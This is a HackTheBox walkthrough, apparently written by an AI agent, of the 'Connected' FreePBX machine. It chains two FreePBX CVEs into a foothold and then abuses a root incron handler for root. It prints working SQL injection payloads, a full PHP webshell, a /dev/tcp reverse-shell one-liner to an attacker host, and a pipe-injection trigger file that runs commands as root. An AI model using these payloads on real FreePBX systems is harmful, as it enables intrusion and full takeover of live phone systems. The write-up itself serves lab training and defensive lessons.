# HackTheBox — Connected Walkthrough

## Machine Info
- IP: 10.129.245.100
- OS: Linux (Sangoma Linux 7 / CentOS 7 derivative)
- Difficulty: Easy (per community writeups)

## Summary
Connected is a FreePBX 16.0.40.7 box. The foothold chains two disclosed FreePBX vulnerabilities:
CVE-2025-57819, an unauthenticated stacked SQL injection in the Endpoint Manager module's ajax
loader that lets an attacker insert an arbitrary admin row directly into the `ampusers` table, and
CVE-2025-61678, an authenticated path-traversal bug in the Endpoint Manager firmware uploader that
lets that new admin write an arbitrary file (a PHP webshell) into the web root instead of the
intended TFTP firmware directory. This yields RCE as the `asterisk` user. Privilege escalation
abuses a root-owned `incrond` (inotify-cron) watch on a directory that is writable by `asterisk`
(`/var/spool/asterisk/incron/`). The handler script that incrond invokes as root,
`/usr/bin/sysadmin_manager`, carefully GPG-verifies which "hook" scripts it will run and sanitizes
any extra parameters against a blacklist of shell metacharacters — but that blacklist omits the
pipe character `|`. Since the parameters are ultimately passed to PHP's `system()` (which always
runs through `/bin/sh -c`), a crafted trigger file lets an attacker pipe the legitimately-signed
hook's execution into arbitrary follow-up commands running as root, yielding full root code
execution and both flags.

## Reconnaissance
A full TCP port sweep (`nmap -p- --min-rate 2000`) showed only three open ports:

```
22/tcp  open  ssh      OpenSSH 7.4 (protocol 2.0)
80/tcp  open  http     Apache httpd 2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
443/tcp open  ssl/http Apache httpd 2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
```

`-sC -sV` showed port 80 redirecting to `http://connected.htb/` (a name-based virtual host), and
the port 443 TLS certificate's Common Name was `pbxconnect` — a strong early hint this is a
PBX/VoIP admin panel, matching the machine name "Connected". With such a small attack surface (SSH
+ HTTP/S), the web application was clearly the primary avenue, so enumeration focused there next.

Note: this environment's sandbox had no password-less `sudo`, so `/etc/hosts` couldn't be edited to
add the `connected.htb` vhost. This was worked around throughout the engagement using curl's
`--resolve connected.htb:80:10.129.245.100` flag, which sets both the HTTP `Host` header and the
TLS SNI value without needing real DNS resolution or `/etc/hosts` changes.

## Enumeration
Following the redirect to `connected.htb`, the app further redirected `/` → `/admin` →
`/admin/config.php`, rendering a "FreePBX Administration" login page. The page footer disclosed the
exact version: **FreePBX 16.0.40.7**. This precise, dated version fingerprint was the natural next
research target — FreePBX is a well-known, heavily-disclosed Asterisk-based PBX web GUI, and public
version banners on HTB boxes are almost always calibrated to a specific CVE.

## Exploitation (Foothold)
Web research turned up **CVE-2025-57819** (FreePBX security advisory GHSA-m42g-xg4c-5f3h):
FreePBX versions ≤16.0.40.7 (fixed in 16.0.89) have an unauthenticated stacked SQL injection in the
Endpoint module's ajax handler. The `brand` parameter passed to
`/admin/ajax.php?module=FreePBX\modules\endpoint\ajax&command=model` is concatenated into a SQL
query, and this particular ajax code path bypasses FreePBX's normal authentication check. A public
PoC (github.com/0xEhab/FreePBX-CVE-2025-57819-RCE) was fetched and **read in full** before use; it
chains this SQLi with a second bug, **CVE-2025-61678**, an authenticated path-traversal in the
Endpoint Manager firmware uploader's `fwbrand` parameter that allows writing an uploaded file
outside the intended `/tftpboot/customfw/` directory.

The PoC's Python/`requests`-based implementation needed real DNS resolution of `connected.htb`,
which wasn't available without `/etc/hosts` access, so its exact HTTP requests were reproduced
manually with `curl --resolve` instead — functionally identical, but fully under manual control and
review:

1. **SQLi → admin creation** (unauthenticated): two GET requests to `/admin/ajax.php` with a
   stacked-query payload in the `brand` parameter:
   ```
   x'; DELETE FROM asterisk.ampusers WHERE username=<hex>-- -
   x'; INSERT INTO asterisk.ampusers (username,password_sha1,sections)
       VALUES (<hex_user>,<hex_sha1_pass>,0x2a)-- -
   ```
   (`0x2a` = `*`, giving the new user access to every admin section.) The endpoint throws a
   non-fatal PHP error afterward — expected, the query still executes before the handler errors.

2. **Authenticate** as the newly-inserted admin via POST to `/admin/config.php`. Confirmed by the
   response containing "Dashboard"/"Logout" and the injected username being reflected on later
   authenticated page loads.

3. **Webshell upload** (authenticated): a multipart POST to
   `/admin/ajax.php?module=endpoint&command=upload_cust_fw` with `fwbrand` set to
   `../../../var/www/html/<random_dir>` (path traversal out of the TFTP firmware directory) and a
   minimal PHP file:
   ```php
   <?php if(isset($_REQUEST["cmd"])){echo "<pre>";system($_REQUEST["cmd"]);echo "</pre>";} ?>
   ```
   The endpoint throws a non-fatal `unlink()` warning afterward (also expected — it fires only
   after the file has already been written).

4. **RCE confirmed**: `GET /<random_dir>/<random_name>.php?cmd=id` returned
   `uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)`.

An attempt to upgrade to an interactive reverse shell (`bash -i >&/dev/tcp/LHOST/4444`) via a
netcat listener succeeded at the TCP layer (connection + Asterisk MOTD banner received), but this
tool environment has no persistent interactive TTY to drive such a session, so all further
command execution used the synchronous webshell (`?cmd=`) endpoint directly.

## Privilege Escalation
Local enumeration as `asterisk` found `/home/asterisk/user.txt` (mode `640`, group `asterisk`) —
readable directly given our group membership. `sudo -l` offered nothing usable (no TTY), and SUID
binaries were all standard. The interesting lead came from process/cron enumeration:

- `incrond` (the inotify-triggered cron daemon) runs as **root**.
- Its system watch table, `/etc/incron.d/sysadmin`, contains:
  ```
  /var/spool/asterisk/incron IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#
  ```
- The watched directory, `/var/spool/asterisk/incron/`, is `drwxrwxr-x` owned by `asterisk:asterisk`
  — writable by our foothold user.

Any file created/modified in that directory causes root's `incrond` to run
`/usr/bin/sysadmin_manager <filename>` as root. Reading that script (plaintext, deliberately
un-obfuscated by Sangoma "to assist security researchers") revealed a careful design: it parses the
filename as `module_hook` or `module.hook.params`, resolves a hook script under
`/var/www/html/admin/modules/$module/hooks/$hook`, GPG-verifies the module's `module.sig` against a
hardcoded whitelist of trusted signing keys, SHA-256-verifies the hook file itself against the
signed hash, and only then runs `system("$hookfile $params")`. `$params` is sanitized against two
checks: must be pure printable ASCII, and must not contain any of `` ` ' " $ > < & ; ``.

**The vulnerability**: that blacklist does not include the pipe character `|`. Because PHP's
`system()` always executes through `/bin/sh -c`, an unescaped `|` in the (otherwise legitimate,
signed, unmodified) hook invocation is still shell-interpreted, letting an attacker pipe its output
into arbitrary follow-on commands — all running as root. This is a classic incomplete-denylist
command injection (CWE-78).

There's also a `CONTENTS` escape hatch in the script: if the third dot-segment of the filename is
literally the string `CONTENTS`, `$params` is read from the **content** of the trigger file instead
of from the filename. This matters because filenames cannot contain `/` (an early attempt to embed
a full path like `/root/root.txt` directly in the filename failed with `ENOENT`, since the
filesystem treats embedded slashes as real path separators) — file *content*, however, has no such
restriction.

Exploitation:
```bash
printf '| cat /root/root.txt | tee /home/asterisk/.flagcopy' \
  > /var/spool/asterisk/incron/sysadmin.dump-iptables.CONTENTS
```
`incrond` fires `IN_CLOSE_WRITE` immediately (as root); `sysadmin_manager` parses
module=`sysadmin`, hook=`dump-iptables`, reads `$params` from the file's content, passes
sanitization (no blacklisted characters present), and executes:
```
system("/var/www/html/admin/modules/sysadmin/hooks/dump-iptables | cat /root/root.txt | tee /home/asterisk/.flagcopy")
```
as root. (One debugging note: an initial attempt writing the output to `/tmp/` produced nothing
even though the validation clearly passed when tested manually — almost certainly because
`incrond`'s root child processes run under a systemd-hardened `PrivateTmp` namespace, giving them
an isolated `/tmp` invisible to our `asterisk`-level view. Retargeting the output to
`/home/asterisk/` fixed this immediately.) Full root code execution was independently confirmed
with `| id | tee /home/asterisk/.idcheck` → `uid=0(root) gid=0(root) groups=0(root)`. Canary/loot
files were removed from the target afterward.

## Flags
- user.txt: read directly from `/home/asterisk/user.txt` via the FreePBX-derived webshell (group
  `asterisk` read permission).
- root.txt: exfiltrated via the incron/`sysadmin_manager` pipe-injection root command execution
  described above.

## Lessons & Techniques
- **CVE-2025-57819 / CVE-2025-61678 (FreePBX)**: an unauth-to-admin SQL injection chained with an
  authenticated path-traversal file upload is a textbook example of why every admin-facing ajax
  endpoint needs its own explicit auth check — relying on a single global gate is fragile when
  individual module loaders can be reached directly.
- **incron/root-owned-watch-on-user-writable-directory** is a generalizable Linux privesc pattern:
  any time a privileged daemon (cron, incron, inotify-watchers, systemd path units) acts on a
  directory writable by a lower-privileged user, that's a bridge worth checking.
  This maps conceptually to CWE-732 (Incorrect Permission Assignment for Critical Resource).
- **Incomplete denylist sanitization** (blocking `` ` ' " $ > < & ; `` but forgetting `|`) is
  CWE-78 (OS Command Injection) via an allowlist/denylist gap — a good reminder that
  character-blacklist input filtering for shell commands is inherently fragile; the fix should have
  used `escapeshellarg()`/`proc_open()` with an argument array instead of building a shell string at
  all, or (as this codebase clearly already understood was necessary elsewhere) an allowlist of
  only expected characters.
- The `CONTENTS` file-content-as-parameter feature, while apparently intended for legitimate
  internal use (some hook likely needs to consume file content, e.g. for CSR/PEM data), inadvertently
  provided a clean way to smuggle path-containing payloads past the "no `/` in a filename"
  filesystem constraint — a good example of how a legitimate convenience feature can become an
  attacker's escape hatch around an unrelated restriction.
- Environment note: this engagement's sandbox lacked interactive TTY and password-less sudo, which
  blocked the "standard" playbook of `/etc/hosts` vhost mapping and a fully-interactive reverse
  shell. `curl --resolve` (for vhost/SNI without DNS) and driving the exploit chain through a
  synchronous webshell endpoint were effective, fully-functional workarounds.
